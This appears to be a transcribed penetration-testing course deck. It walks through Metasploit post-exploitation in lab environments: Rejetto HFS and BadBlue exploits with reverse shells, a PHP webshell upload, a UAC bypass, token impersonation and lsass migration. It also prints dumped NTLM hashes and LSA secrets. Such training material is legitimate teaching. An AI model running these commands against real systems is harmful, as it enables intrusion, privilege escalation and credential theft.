- The post exploitation phase of a penetration test consists of various techniques like:
  - Local Enumeration
  - Privilege Escalation
  - Dumping Hashes
  - Establishing Persistence
  - Clearing Your Tracks
  - Pivoting

## PAGE 15

**[1]**

### Meterpreter

- The Meterpreter (Meta-Interpreter) payload is an advanced multi-functional payload that operates via DLL injection and is executed in memory on the target system, consequently making it difficult to detect.
- It communicates over a stager socket and provides an attacker with an interactive command interpreter on the target system that facilitates the execution of system commands, file system navigation, keylogging and much more.
- Meterpreter also allows us to load custom script and plugins dynamically.
- MSF provides us with various types of meterpreter payloads that can be used based on the target environment and the OS architecture.

**[2]**

```text
msf5 exploit(unix/webapp/xoda_file_upload) > sessions

Active sessions
===============

  Id  Name  Type         Information                       Connection
  --  ----  ----         -----------                       ----------
  1         meterpreter  php/linux www-data (33) @ victim-1  192.3.56.2:4444 -> 192.3.56.3:36462 (192.3.56.3)

msf5 exploit(unix/webapp/xoda_file_upload) > sessions -h
Usage: sessions [options] or sessions [id]

Active session manipulation and interaction.

OPTIONS:

    -C <opt>  Run a Meterpreter Command on the session given with -i, or all
    -K        Terminate all sessions
    -S <opt>  Row search filter.
    -c <opt>  Run a command on the session given with -i, or all
    -d        List all inactive sessions
    -h        Help banner
    -i <opt>  Interact with the supplied session ID
    -k        Terminate sessions by session ID and/or range
    -l        List all active sessions
    -n <opt>  Name or rename a session by ID
    -q        Quiet mode
    -s <opt>  Run a script or module on the session given with -i, or all
    -t <opt>  Set a response timeout (default: 15)
    -u <opt>  Upgrade a shell to a meterpreter session on many platforms
    -v        List all active sessions in verbose mode
    -x        Show extended information in the session table

Many options allow specifying session ranges using commas and dashes.
For example:  sessions -s checkvm -i 1,3-5  or  sessions -k 1-2,5,6
```

## PAGE 16

**[1]**

```text
meterpreter > cat flag1
5c50a439f040922188a22f88cecc5277
meterpreter > edit flag1
```

`[screenshot ends here — the editor opens below the visible area]`

**[2]**

```text
meterpreter > download flag5.zip
[*] Downloading: flag5.zip -> flag5.zip
[*] Downloaded 208.00 B of 208.00 B (100.0%): flag5.zip -> flag5.zip
[*] download : flag5.zip -> flag5.zip
```

**[3]**

```text
meterpreter > checksum md5 /bin/bash
164ebd6889588da166a52ca0d57b9004  /bin/bash
meterpreter > getenv PATH

Environment Variables
=====================

Variable  Value
--------  -----
PATH      /usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
```

## PAGE 17

**[1]**

```text
meterpreter > search -d /usr/bin -f *backdoor*
Found 1 result...
	/usr/bin\backdoor (66 bytes)
meterpreter > search -f *.jpg
No files matching your search were found.
meterpreter > search -f *.php
Found 5 results...
	.\config.php (1284 bytes)
	.\functions.php (40563 bytes)
	.\index.php (57739 bytes)
	.\phpinfo.php (19 bytes)
	.\zipstream.php (18850 bytes)
meterpreter >
```

## PAGE 18

**[1]**

```text
lcd /root/Desktop/tools

meterpreter >

meterpreter > lcd /root/Desktop/tools
meterpreter > pwd
/app

meterpreter > lls

Listing Local: /root/Desktop/tools

Mode              Size  Type  Last modified              Name
----              ----  ----  -------------              ----
40755/rwxr-xr-x   4096  dir   2024-06-26 14:50:44 +0530  AWSBucketDump
40755/rwxr-xr-x   4096  dir   2024-06-18 18:12:32 +0530  Delorean
40755/rwxr-xr-x   4096  dir   2024-06-18 18:12:30 +0530  JohnTheRipper
40755/rwxr-xr-x   4096  dir   2024-06-18 18:20:23 +0530  LinEnum
40755/rwxr-xr-x   4096  dir   2024-07-03 16:41:53 +0530  UACME
40755/rwxr-xr-x   4096  dir   2024-06-18 18:12:31 +0530  firepwd
40755/rwxr-xr-x   4096  dir   2024-06-18 18:12:32 +0530  ircsnapshot
40755/rwxr-xr-x   4096  dir   2024-06-18 18:12:35 +0530  known_hosts-hashcat
40755/rwxr-xr-x   4096  dir   2024-06-18 18:12:30 +0530  portable
40755/rwxr-xr-x   4096  dir   2024-06-18 18:12:34 +0530  reGeorg
40755/rwxr-xr-x   4096  dir   2024-06-18 18:12:32 +0530  scripts
40755/rwxr-xr-x   4096  dir   2024-06-26 14:49:36 +0530  srtp-decrypt
40755/rwxr-xr-x   4096  dir   2024-06-18 18:12:29 +0530  steganography
```

Step 19: Upload a PHP webshell to app directory of the remote machine.

Command:

```text
upload /usr/share/webshells/php/php-backdoor.php
```

```text
meterpreter >
meterpreter > upload /usr/share/webshells/php/php-backdoor.php
[*] Uploading  : /usr/share/webshells/php/php-backdoor.php → php-backdoor.php
[*] Uploaded -1.00 B of 2.73 KiB (-0.04%): /usr/share/webshells/php/php-backdoor.php → php-backdoor.php
[*] Completed  : /usr/share/webshells/php/php-backdoor.php → php-backdoor.php
meterpreter >
```

## PAGE 19

**[1]**

```text
msf5 post(multi/manage/shell_to_meterpreter) > sessions -u 1
[*] Executing 'post/multi/manage/shell_to_meterpreter' on session(s): [1]
[*] Upgrading session ID: 1
[*] Starting exploit/multi/handler
[*] Started reverse TCP handler on 192.136.51.2:4433
[*] Sending stage (985320 bytes) to 192.136.51.3
[*] Meterpreter session 3 opened (192.136.51.2:4433 -> 192.136.51.3:34296) at 2021-11-23 22:42:27 +0000
```

**[2]**

### Windows Post Exploitation Modules

- The MSF provides us with various post exploitation modules for both Windows and Linux.
- We can utilize these post exploitation modules to enumerate information about the Windows system we currently have access to:
  - Enumerate user privileges
  - Enumerate logged on users
  - VM check
  - Enumerate installed programs
  - Enumerate AVs
  - Enumerate computers connected to domain
  - Enumerate installed patches
  - Enumerate shares

**[3]**

```text
msf5 > workspace -a windows_post
[*] Added workspace: windows_post
[*] Workspace: windows_post

msf5 > setg RHOSTS 10.2.23.169
RHOSTS => 10.2.23.169

msf5 > db_nmap -sV 10.2.23.169
```

## PAGE 20

**[1]**

```text
[*] Nmap: PORT      STATE SERVICE     VERSION
[*] Nmap: 80/tcp    open  http        HttpFileServer httpd 2.3
[*] Nmap: 135/tcp   open  msrpc       Microsoft Windows RPC
[*] Nmap: 139/tcp   open  netbios-ssn Microsoft Windows netbios-ssn
[*] Nmap: 445/tcp   open  microsoft-ds Microsoft Windows Server 2008 R2 - 2012 microsoft-ds
[*] Nmap: 3389/tcp  open  ssl/ms-wbt-server?
[*] Nmap: 49152/tcp open  msrpc       Microsoft Windows RPC
[*] Nmap: 49153/tcp open  msrpc       Microsoft Windows RPC
[*] Nmap: 49154/tcp open  msrpc       Microsoft Windows RPC
[*] Nmap: 49155/tcp open  msrpc       Microsoft Windows RPC
```

**[2]**

```text
meterpreter > getsystem
...got system via technique 1 (Named Pipe Impersonation (In Memory/Admin)).

meterpreter > getuid
Server username: NT AUTHORITY\SYSTEM

meterpreter > hashdump
[-] priv_passwd_get_sam_hashes: Operation failed: The parameter is incorrect.
meterpreter > show_mount

Mounts / Drives
===============

Name  Type   Size (Total)  Size (Free)  Mapped to
----  ----   ------------  -----------  ---------
C:\   fixed  29.66 GiB     8.49 GiB

Total mounts/drives: 1
```

**[3]**

```text
msf5 exploit(windows/http/rejetto_hfs_exec) > use post/windows/manage/migrate
msf5 post(windows/manage/migrate) > show options

Module options (post/windows/manage/migrate):

   Name       Current Setting  Required  Description
   ----       ---------------  --------  -----------
   KILL       false            no        Kill original process for the session.
   NAME                        no        Name of process to migrate to.
   PID        0                no        PID of process to migrate to.
   PPID       0                no        Process Identifier for PPID spoofing when creating a new process. (0 = no PPID spoofing).
   PPID_NAME                   no        Name of process for PPID spoofing when creating a new process.
   SESSION                     yes       The session to run this module on.
   SPAWN      true             no        Spawn process to migrate to. If set, notepad.exe is used.

msf5 post(windows/manage/migrate) > set SESSION 1
SESSION => 1

msf5 post(windows/manage/migrate) > run

[*] Running module against WIN-OMCNBKR66MN
[*] Current server process: Explorer.EXE (2212)
[-] Post failed: NoMethodError undefined method `downcase' for nil:NilClass
```

## PAGE 21

**[1]**

```text
Module options (post/windows/gather/enum_logged_on_users):

   Name     Current Setting  Required  Description
   ----     ---------------  --------  -----------
   CURRENT  true             yes       Enumerate currently logged on users
   RECENT   true             yes       Enumerate Recently logged on users
   SESSION                   yes       The session to run this module on.

msf5 post(windows/gather/enum_logged_on_users) > set SESSION 1
SESSION => 1
msf5 post(windows/gather/enum_logged_on_users) > run

[*] Running against session 1

Current Logged Users
====================

 SID                                            User
 ---                                            ----
 S-1-5-21-2563855374-3215282501-1490390052-500  WIN-OMCNBKR66MN\Administrator

[+] Results saved in: /root/.msf4/loot/20211124045935_windows_post_10.2.23.169_host.users.activ_656575.txt

Recently Logged Users
=====================

 SID                                            Profile Path
 ---                                            ------------
 S-1-5-18                                       %systemroot%\system32\config\systemprofile
 S-1-5-19                                       C:\Windows\ServiceProfiles\LocalService
 S-1-5-20                                       C:\Windows\ServiceProfiles\NetworkService
 S-1-5-21-2563855374-3215282501-1490390052-500  C:\Users\Administrator
```

**[2]**

```text
msf5 post(windows/gather/checkvm) > use post/windows/gather/enum_applications
msf5 post(windows/gather/enum_applications) > show options

Module options (post/windows/gather/enum_applications):

   Name     Current Setting  Required  Description
   ----     ---------------  --------  -----------
   SESSION                   yes       The session to run this module on.

msf5 post(windows/gather/enum_applications) > set SESSION 1
SESSION => 1
msf5 post(windows/gather/enum_applications) > run

[*] Enumerating applications installed on WIN-OMCNBKR66MN

Installed Applications
======================

 Name                                Version
 ----                                -------
 AWS PV Drivers                      8.3.3
 AWS Tools for Windows               3.15.1084
 Amazon SSM Agent                    2.3.842.0
 Amazon SSM Agent                    2.3.842.0
 EC2ConfigService                    4.9.4222.0
 EC2ConfigService                    4.9.4222.0
 EC2ConfigService                    4.9.4222.0
 Mozilla Firefox 80.0.1 (x86 en-US)  80.0.1
 Mozilla Maintenance Service         80.0.1
 aws-cfn-bootstrap                   1.4.33
```

## PAGE 22

**[1]**

```text
msf5 post(windows/gather/enum_applications) > loot

Loot
====

host         service            type        name                content      info                    path
----         -------            ----        ----                -------      ----                    ----
10.2.23.169  host.users.active  text/plain  active_users.txt    text/plain   Active Users            /root/.msf4/loot/20211124045935_windows_post_10.2.23.169_host.users.activ_656575.txt
10.2.23.169  host.users.recent  text/plain  recent_users.txt    text/plain   Recent Users            /root/.msf4/loot/20211124045936_windows_post_10.2.23.169_host.users.recen_263398.txt
10.2.23.169  host.applications  text/plain  applications.txt    text/plain   Installed Applications  /root/.msf4/loot/20211124050205_windows_post_10.2.23.169_host.application_204896.txt
```

`[each path wraps onto a second line in the console; the two halves are joined here]`

**[2]**

```text
msf5 post(windows/gather/enum_av_excluded) > set SESSION 1
SESSION => 1
msf5 post(windows/gather/enum_av_excluded) > run

[*] Enumerating Excluded Paths for AV on WIN-OMCNBKR66MN
[+] Found Windows Defender

No extension exclusions for Windows Defender
No path exclusions for Windows Defender
No process exclusions for Windows Defender
```

**[3]**

```text
msf5 post(windows/gather/enum_computers) > search enum_patches

Matching Modules
================

   #  Name                                    Disclosure Date  Rank    Check  Description
   -  ----                                    ---------------  ----    -----  -----------
   0  post/windows/gather/enum_patches                         normal  No     Windows Gather Applied Patches

msf5 post(windows/gather/enum_computers) > use post/windows/gather/enum_patches
msf5 post(windows/gather/enum_patches) > show options

Module options (post/windows/gather/enum_patches):

   Name       Current Setting       Required  Description
   ----       ---------------       --------  -----------
   KB         KB2871997, KB2928120  yes       A comma separated list of KB patches to search for
   MSFLOCALS  true                  yes       Search for missing patches for which there is a MSF local module
   SESSION                          yes       The session to run this module on.

msf5 post(windows/gather/enum_patches) > set SESSION 1
SESSION => 1
msf5 post(windows/gather/enum_patches) > run

[-] Known bug in WMI query, try migrating to another process
```

## PAGE 23

**[1]**

```text
msf5 post(windows/gather/enum_patches) > use post/windows/gather/enum_shares
msf5 post(windows/gather/enum_shares) > show options

Module options (post/windows/gather/enum_shares):

   Name     Current Setting  Required  Description
   ----     ---------------  --------  -----------
   CURRENT  true             yes       Enumerate currently configured shares
   ENTERED  true             yes       Enumerate Recently entered UNC Paths in the Run Dialog
   RECENT   true             yes       Enumerate Recently mapped shares
   SESSION                   yes       The session to run this module on.

msf5 post(windows/gather/enum_shares) > set SESSION 1
SESSION => 1
msf5 post(windows/gather/enum_shares) > run

[*] Running against session 1

The following shares were found:
[*] Name: print$
```

`[screenshot ends here — the share list continues below the capture]`

**[2]**

### Bypassing UAC

- User Account Control (UAC) is a Windows security feature introduced in Windows Vista that is used to prevent unauthorized changes from being made to the operating system.
- UAC is used to ensure that changes to the operating system require approval from the administrator.
- We can utilize the "Windows Escalate UAC Protection Bypass (In Memory Injection)" module to bypass UAC by utilizing the trusted publisher certificate through process injection. It will spawn a second shell that has the UAC flag turned off.

`[UAC consent dialog]`

```text
User Account Control
Do you want to allow this app to make changes to your device?

Windows Command Processor

Verified publisher: Microsoft Windows

Show more details

        Yes        No
```

## PAGE 24

**[1]**

```text
msf6 > workspace -a UACBypass
[*] Added workspace: UACBypass
[*] Workspace: UACBypass

msf6 > setg RHOSTS 10.2.29.131
RHOSTS => 10.2.29.131

msf6 > db_nmap -sV 10.2.29.131
[*] Nmap: Starting Nmap 7.91 ( https://nmap.org ) at 2021-11-24 06:38 IST
[*] Nmap: Stats: 0:00:42 elapsed; 0 hosts completed (1 up), 1 undergoing Service Scan
[*] Nmap: Service scan Timing: About 36.36% done; ETC: 06:40 (0:01:08 remaining)
[*] Nmap: Nmap scan report for 10.2.29.131
[*] Nmap: Host is up (0.0034s latency).
[*] Nmap: Not shown: 989 closed ports
[*] Nmap: PORT      STATE SERVICE     VERSION
[*] Nmap: 80/tcp    open  http        HttpFileServer httpd 2.3
[*] Nmap: 135/tcp   open  msrpc       Microsoft Windows RPC
[*] Nmap: 139/tcp   open  netbios-ssn Microsoft Windows netbios-ssn
[*] Nmap: 445/tcp   open  microsoft-ds Microsoft Windows Server 2008 R2 - 2012 microsoft-ds
[*] Nmap: 3389/tcp  open  ssl/ms-wbt-server?
[*] Nmap: 49152/tcp open  msrpc       Microsoft Windows RPC
[*] Nmap: 49153/tcp open  msrpc       Microsoft Windows RPC
[*] Nmap: 49154/tcp open  msrpc       Microsoft Windows RPC
[*] Nmap: 49155/tcp open  msrpc       Microsoft Windows RPC
[*] Nmap: 49156/tcp open  msrpc       Microsoft Windows RPC
[*] Nmap: 49163/tcp open  msrpc       Microsoft Windows RPC
[*] Nmap: Service Info: OSs: Windows, Windows Server 2008 R2 - 2012; CPE: cpe:/o:microsoft:windows
[*] Nmap: Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
[*] Nmap: Nmap done: 1 IP address (1 host up) scanned in 68.70 seconds
```

**[2]**

```text
msf6 exploit(windows/http/rejetto_hfs_exec) > run

[*] Started reverse TCP handler on 10.10.5.2:4444
[*] Using URL: http://0.0.0.0:8080/86LmdmeR9uJ
[*] Local IP: http://10.10.5.2:8080/86LmdmeR9uJ
[*] Server started.
[*] Sending a malicious request to /
/usr/share/metasploit-framework/modules/exploits/windows/http/rejetto_hfs_exec.rb:110: warning: URI.escape is obsolete
/usr/share/metasploit-framework/modules/exploits/windows/http/rejetto_hfs_exec.rb:110: warning: URI.escape is obsolete
[*] Payload request received: /86LmdmeR9uJ
[*] Sending stage (200262 bytes) to 10.2.29.131
[*] Meterpreter session 1 opened (10.10.5.2:4444 -> 10.2.29.131:49191) at 2021-11-24 06:41:21 +0530
[!] Tried to delete %TEMP%\baLpquYZy.vbs, unknown result
[*] Server stopped.

meterpreter > sysinfo
Computer        : VICTIM
OS              : Windows 2012 R2 (6.3 Build 9600).
Architecture    : x64
System Language : en_US
Domain          : WORKGROUP
Logged On Users : 2
Meterpreter     : x64/windows

meterpreter > getuid
Server username: VICTIM\admin
```

**[3]**

```text
meterpreter > getsystem
[-] 2001: Operation failed: Access is denied. The following was attempted:
[-] Named Pipe Impersonation (In Memory/Admin)
[-] Named Pipe Impersonation (Dropper/Admin)
[-] Token Duplication (In Memory/Admin)
[-] Named Pipe Impersonation (RPCSS variant)
```

## PAGE 25

**[1]**

```text
meterpreter >

Enabled Process Privileges
==========================

 Name
 ----
 SeChangeNotifyPrivilege
 SeIncreaseWorkingSetPrivilege
 SeShutdownPrivilege
 SeTimeZonePrivilege
 SeUndockPrivilege
```

**[2]**

```text
meterpreter > shell
Process 2144 created.
Channel 2 created.
Microsoft Windows [Version 6.3.9600]
(c) 2013 Microsoft Corporation. All rights reserved.

C:\Users\admin\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup>net users

User accounts for \\VICTIM

-------------------------------------------------------------------------------
admin                    Administrator            Guest
The command completed successfully.


C:\Users\admin\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup>net localgroup administrators

Alias name     administrators
Comment        Administrators have complete and unrestricted access to the computer/domain

Members

-------------------------------------------------------------------------------
admin
Administrator
The command completed successfully.
```

## PAGE 26

**[1]**

```text
msf6 exploit(windows/local/bypassuac_injection) > show options

Module options (exploit/windows/local/bypassuac_injection):

   Name     Current Setting  Required  Description
   ----     ---------------  --------  -----------
   SESSION                   yes       The session to run this module on.

Payload options (windows/x64/meterpreter/reverse_tcp):

   Name      Current Setting  Required  Description
   ----      ---------------  --------  -----------
   EXITFUNC  process          yes       Exit technique (Accepted: '', seh, thread, process, none)
   LHOST     10.10.5.2        yes       The listen address (an interface may be specified)
   LPORT     4444             yes       The listen port

Exploit target:

   Id  Name
   --  ----
   0   Windows x86

msf6 exploit(windows/local/bypassuac_injection) > set SESSION 1
SESSION => 1
```

**[2]**

```text
msf6 exploit(windows/local/bypassuac_injection) > set LPORT 4433
LPORT => 4433

msf6 exploit(windows/local/bypassuac_injection) > run

[*] Started reverse TCP handler on 10.10.5.2:4433
[+] Windows 2012 R2 (6.3 Build 9600). may be vulnerable.
[*] UAC is Enabled, checking level...
[+] Part of Administrators group! Continuing...
[+] UAC is set to Default
[+] BypassUAC can bypass this setting, continuing...
[-] Exploit aborted due to failure: bad-config: x86 Target Selected for x64 System
[*] Exploit completed, but no session was created.

msf6 exploit(windows/local/bypassuac_injection) > set TARGET
set TARGET 0  set TARGET 1  set TARGET Windows\ x64  set TARGET Windows\ x86
msf6 exploit(windows/local/bypassuac_injection) > set TARGET Windows\ x64
TARGET => Windows x64

msf6 exploit(windows/local/bypassuac_injection) > run

[*] Started reverse TCP handler on 10.10.5.2:4433
[+] Windows 2012 R2 (6.3 Build 9600). may be vulnerable.
[*] UAC is Enabled, checking level...
[+] Part of Administrators group! Continuing...
[+] UAC is set to Default
[+] BypassUAC can bypass this setting, continuing...
[*] Uploading the Payload DLL to the filesystem...
[*] Spawning process with Windows Publisher Certificate, to inject into...
[+] Successfully injected payload in to process: 1016
[*] Sending stage (200262 bytes) to 10.2.29.131
[*] Meterpreter session 2 opened (10.10.5.2:4433 -> 10.2.29.131:49200) at 2021-11-24 06:47:55 +0530
```

## PAGE 27

**[1]**

```text
meterpreter > sysinfo
Computer        : VICTIM
OS              : Windows 2012 R2 (6.3 Build 9600).
Architecture    : x64
System Language : en_US
Domain          : WORKGROUP
Logged On Users : 2
Meterpreter     : x64/windows

meterpreter > getuid
Server username: VICTIM\admin

meterpreter > getsystem
...got system via technique 1 (Named Pipe Impersonation (In Memory/Admin)).

meterpreter > getuid
Server username: NT AUTHORITY\SYSTEM
```

**[2]**

### Windows Access Tokens

- Windows access tokens are a core element of the authentication process on Windows and are created and managed by the Local Security Authority Subsystem Service (LSASS).
- A Windows access token is responsible for identifying and describing the security context of a process or thread running on a system. Simply put, an access token can be thought of as a temporary key akin to a web cookie that provides users with access to a system or network resource without having to provide credentials each time a process is started or a system resource is accessed.
- Access tokens are generated by the winlogon.exe process every time a user authenticates successfully and includes the identity and privileges of the user account associated with the thread or process. This token is then attached to the userinit.exe process, after which all child processes started by a user will inherit a copy of the access token from their creator and will run under the privileges of the same access token.

## PAGE 28

**[1]**

### Windows Access Tokens

- Windows access tokens are categorized based on the varying security levels assigned to them. These security levels are used to determine the privileges that are assigned to a specific token.
- An access token will typically be assigned one of the following security levels:
  - Impersonate-level tokens are created as a direct result of a non-interactive login on Windows, typically through specific system services or domain logons.
  - Delegate-level tokens are typically created through an interactive login on Windows, primarily through a traditional login or through remote access protocols such as RDP.
- Impersonate-level tokens can be used to impersonate a token on the local system and not on any external systems that utilize the token.
- Delegate-level tokens pose the largest threat as they can be used to impersonate tokens on any system.

**[2]**

### Windows Privileges

- The process of impersonating access tokens to elevate privileges on a system will primarily depend on the privileges assigned to the account that has been exploited to gain initial access as well as the impersonation or delegation tokens available.
- The following are the privileges that are required for a successful impersonation attack:
  - **SeAssignPrimaryToken:** This allows a user to impersonate tokens.
  - **SeCreateToken:** This allows a user to create an arbitrary token with administrative privileges.
  - **SeImpersonatePrivilege:** This allows a user to create a process under the security context of another user typically with administrative privileges.

## PAGE 29

**[1]**

### The Incognito Module

- Incognito is a built-in meterpreter module that was originally a standalone application that allows you to impersonate user tokens after successful exploitation.
- We can use the incognito module to display a list of available tokens that we can impersonate.

**[2]**

```text
meterpreter > sysinfo
Computer        : ATTACKDEFENSE
OS              : Windows 2016+ (10.0 Build 17763).
Architecture    : x64
System Language : en_US
Meterpreter     : x64/windows

meterpreter > getuid
Server username: NT AUTHORITY\LOCAL SERVICE

meterpreter > getprivs

Enabled Process Privileges
==========================

 Name
 ----
 SeAssignPrimaryTokenPrivilege
 SeAuditPrivilege
 SeChangeNotifyPrivilege
 SeCreateGlobalPrivilege
 SeImpersonatePrivilege
 SeIncreaseQuotaPrivilege
 SeIncreaseWorkingSetPrivilege
 SeSystemtimePrivilege
 SeTimeZonePrivilege
```

## PAGE 30

**[1]**

```text
meterpreter > hashdump
[-] priv_passwd_get_sam_hashes: Operation failed: The parameter is incorrect.

meterpreter >
```

**[2]**

```text
meterpreter > cd C:\\
meterpreter > cd Users
meterpreter > cd Administrator
[-] stdapi_fs_chdir: Operation failed: Access is denied.
meterpreter >
```

**[3]**

```text
meterpreter > load incognito

Loading extension incognito...Success.

meterpreter > list_tokens -u

[-] Warning: Not currently running as SYSTEM, not all tokens will be available
Call rev2self if primary process token is SYSTEM

Delegation Tokens Available
========================================
ATTACKDEFENSE\Administrator
NT AUTHORITY\LOCAL SERVICE

Impersonation Tokens Available
========================================
No tokens available

meterpreter > impersonate_token "ATTACKDEFENSE\Administrator"

[-] Warning: Not currently running as SYSTEM, not all tokens will be available
Call rev2self if primary process token is SYSTEM

[+] Delegation token available
[+] Successfully impersonated user ATTACKDEFENSE\Administrator

meterpreter > getuid
Server username: ATTACKDEFENSE\Administrator

meterpreter > hashdump
[-] priv_passwd_get_sam_hashes: Operation failed: Access is denied.
```

**[4]**

```text
meterpreter > migrate 3544

[*] Migrating from 4704 to 3544...
[*] Migration completed successfully.
meterpreter > hashdump
Administrator:500:aad3b435b51404eeaad3b435b51404ee:5c4d59391f656d5958dab124ffeabc20:::
DefaultAccount:503:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
student:1008:aad3b435b51404eeaad3b435b51404ee:bd4ca1fbe028f3c5066467a7f6a73b0b:::
WDAGUtilityAccount:504:aad3b435b51404eeaad3b435b51404ee:58f8e0214224aebc2c5f82fb7cb47ca1:::
```

## PAGE 31

**[1]**

### Mimikatz

- Mimikatz is a Windows post-exploitation tool written by Benjamin Delpy (@gentilkiwi). It allows for the extraction of plaintext credentials from memory, password hashes from local SAM databases, and more.
- The SAM (Security Account Manager) database, is a database file on Windows systems that stores users passwords and can be used to authenticate users both locally and remotely.
- We can utilize the pre-built mimikatz executable, alternatively, if we have access to a meterpreter session on a Windows target, we can utilize the inbuilt meterpreter extension Kiwi.
- Kiwi allows us to dynamically execute Mimikatz on the target system without touching the disk.

**[2]**

**Attacker Machine — Target Machine**

```text
Workspace: Mimikatz
msf6 > setg RHOSTS 10.2.16.222
RHOSTS => 10.2.16.222

msf6 > db_nmap -sV 10.2.16.222
[*] Nmap: Starting Nmap 7.91 ( https://nmap.org ) at 2021-11-25 03:59 IST
[*] Nmap: Nmap scan report for 10.2.16.222
[*] Nmap: Host is up (0.0032s latency).
[*] Nmap: Not shown: 994 closed ports
[*] Nmap: PORT     STATE SERVICE       VERSION
[*] Nmap: 80/tcp   open  http          BadBlue httpd 2.7
[*] Nmap: 135/tcp  open  msrpc         Microsoft Windows RPC
[*] Nmap: 139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
[*] Nmap: 445/tcp  open  microsoft-ds?
[*] Nmap: 3389/tcp open  ms-wbt-server Microsoft Terminal Services
[*] Nmap: 5357/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
[*] Nmap: Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows
[*] Nmap: Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
[*] Nmap: Nmap done: 1 IP address (1 host up) scanned in 14.17 seconds

msf6 > search badblue 2.7

Matching Modules
================

   #  Name                                    Disclosure Date  Rank   Check  Description
   -  ----                                    ---------------  ----   -----  -----------
   0  exploit/windows/http/badblue_passthru   2007-12-10       great  No     BadBlue 2.72b PassThru Buffer Overflow

Interact with a module by name or index. For example info 0, use 0 or use exploit/windows/http/badblue_passthru

msf6 > use exploit/windows/http/badblue_passthru
[*] No payload configured, defaulting to windows/meterpreter/reverse_tcp
msf6 exploit(windows/http/badblue_passthru) > show options
```

`[screenshot ends here — the options table is below the visible area]`

## PAGE 32

**[1]**

```text
msf6 exploit(windows/http/badblue_passthru) > set target
set target 0  set target BadBlue\ 2.72b\ Universal  set target 1  set target BadBlue\ EE\ 2.7\ Universal
msf6 exploit(windows/http/badblue_passthru) > set target BadBlue\ EE\ 2.7\ Universal
target => BadBlue EE 2.7 Universal

msf6 exploit(windows/http/badblue_passthru) > exploit

[*] Started reverse TCP handler on 10.10.5.2:4444
[*] Trying target BadBlue EE 2.7 Universal...
[*] Sending stage (175174 bytes) to 10.2.16.222
[*] Meterpreter session 1 opened (10.10.5.2:4444 -> 10.2.16.222:50108) at 2021-11-25 04:02:33 +0530
```

**[2]**

```text
meterpreter > getuid
Server username: ATTACKDEFENSE\Administrator

meterpreter > pgrep lsass
792

meterpreter > migrate 792
[*] Migrating from 4944 to 792...
[*] Migration completed successfully.

meterpreter > sysinfo
Computer        : ATTACKDEFENSE
OS              : Windows 2016+ (10.0 Build 17763).
Architecture    : x64
System Language : en_US
Domain          : WORKGROUP
Logged On Users : 1
Meterpreter     : x64/windows
```

**[3]**

```text
meterpreter > creds_all

[+] Running as SYSTEM
[*] Retrieving all credentials

msv credentials
===============

Username       Domain         NTLM                              SHA1
--------       ------         ----                              ----
Administrator  ATTACKDEFENSE  e3c61a68f1b89ee6c8ba9507378dc88d  fa62275e30d286c09d30d8fece82664eb34323ef

wdigest credentials
===================

Username       Domain         Password
--------       ------         --------
(null)         (null)         (null)
ATTACKDEFENSE$ WORKGROUP      (null)
Administrator  ATTACKDEFENSE  (null)

kerberos credentials
====================

Username       Domain         Password
--------       ------         --------
(null)         (null)         (null)
Administrator  ATTACKDEFENSE  (null)
attackdefense$ WORKGROUP      (null)
```

## PAGE 33

**[1]**

```text
meterpreter > lsa_dump_sam
[+] Running as SYSTEM
[*] Dumping SAM
Domain : ATTACKDEFENSE
SysKey : 377af0de68bdc918d22c57a263d38326
Local SID : S-1-5-21-3688751335-3073641799-161370460

SAMKey : 858f5bda5c99e45094a6a1387241a33d

RID : 000001f4 (500)
User : Administrator
Hash NTLM: e3c61a68f1b89ee6c8ba9507378dc88d

RID : 000001f5 (501)
User : Guest

RID : 000001f7 (503)
User : DefaultAccount

RID : 000001f8 (504)
User : WDAGUtilityAccount
Hash NTLM: 58f8e0214224aebc2c5f82fb7cb47ca1

RID : 000003f0 (1008)
User : student
Hash NTLM: bd4ca1fbe028f3c5066467a7f6a73b0b
```

**[2]**

```text
meterpreter > lsa_dump_secrets
[+] Running as SYSTEM
[*] Dumping LSA secrets
Domain : ATTACKDEFENSE
SysKey : 377af0de68bdc918d22c57a263d38326

Local name : ATTACKDEFENSE ( S-1-5-21-3688751335-3073641799-161370460 )
Domain name : WORKGROUP

Policy subsystem is : 1.18
LSA Key(s) : 1, default {47980b9c-8bd1-89c9-bfb5-0c4fca25e625}
  [00] {47980b9c-8bd1-89c9-bfb5-0c4fca25e625} 247e7be223db5e50291fc0fcec276ff8236c32a8a6183c5a0d0b6b044590ce06

Secret : DPAPI_SYSTEM
cur/hex : 01 00 00 00 34 5e 65 80 f9 04 a4 8c a5 0e 6c 74 6c d2 c3 b8 8e 7a ca c3 a3 3b 0e 6e 0a 64 f3 12 fc c7 92 67 a3 2f d5 d1 e4 41 33 ac
full: 345e6580f904a48ca50e6c746cd2c3b88e7acac3a33b0e6e0a64f312fcc79267a32fd5d1e44133ac
m/u : 345e6580f904a48ca50e6c746cd2c3b88e7acac3 / a33b0e6e0a64f312fcc79267a32fd5d1e44133ac
old/hex : 01 00 00 00 c1 3a 28 e3 94 7b 64 5d 94 29 b4 c9 1c 9b 0c b1 b6 5a aa 2c 34 4d ee ed 86 74 0f 12 25 37 8c 38 69 b3 b4 53 b6 37 86 44
full: c13a28e3947b645d9429b4c91c9b0cb1b65aaa2c344deeed86740f1225378c3869b3b453b6378644
m/u : c13a28e3947b645d9429b4c91c9b0cb1b65aaa2c / 344deeed86740f1225378c3869b3b453b6378644

Secret : NL$KM
cur/hex : 8d d2 8e 67 54 58 89 b1 c9 53 b9 5b 46 a2 b3 66 d4 3b 95 80 92 7d 67 78 b7 1d f9 2d a5 55 b7 a3 61 aa 4d 86 95 85 43 86 e3 12 9e c4 91 cf 9a 5b d8 bb 0d ae fa d3 41 e0 d8 66 3d 19 75 a2 d1 b2
